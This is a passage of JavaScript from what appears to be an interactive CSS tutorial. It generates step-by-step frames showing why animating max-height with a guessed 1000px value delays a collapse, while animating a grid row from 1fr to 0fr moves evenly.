            const frames = [0, 100, 200, 300, 360, 380, 400].map((ms) => {
                const limit = isMax ? 1000 * (1 - ms / 400) : 100 * (1 - ms / 400);
                const visible = Math.round(Math.min(100, limit));
                const idle = isMax && ms > 0 && visible === 100;
                return {
                    stage: stackHTML(
                        rowHTML("time", [{ t: ms + "ms of 400ms", c: "is-act" }]),
                        rowHTML(isMax ? "max-height" : "row height", [{ t: Math.round(limit) + "px", c: "is-act" }]),
                        rowHTML("user sees", [{ t: visible + "px", c: idle ? "is-out" : "is-done" }])
                    ),
                    note: isMax
                        ? ms === 0
                            ? "The user clicks. The limit starts at <code>1000px</code>, but the content is only <code>100px</code> high."
                            : idle
                                ? "The limit is <code>" + Math.round(limit) + "px</code>, still not below the content height. Nothing moves on the screen."
                                : "Only now is the limit below <code>100px</code>. The whole visible movement must fit into the last 40ms."
                        : ms === 0
                            ? "The user clicks. The row is <code>1fr</code>, which is exactly the content height: <code>100px</code>."
                            : "The row shrinks with the time: <code>" + visible + "px</code> are visible after <code>" + ms + "ms</code>.",
                };
            });
            frames.push({
                stage: rowHTML("result", [isMax ? { t: "360ms delay + 40ms snap", c: "is-out" } : { t: "400ms of even movement", c: "is-done" }]),
                note: isMax
                    ? "<b>Conclusion.</b> The browser animates the limit, not the content. With a guess of <code>1000px</code>, 90% of the closing time shows no change."
                    : "<b>Conclusion.</b> <code>1fr</code> to <code>0fr</code> starts at the real height, so every millisecond is visible and no guess is needed.",
            });
            return frames;
        },
    };
});
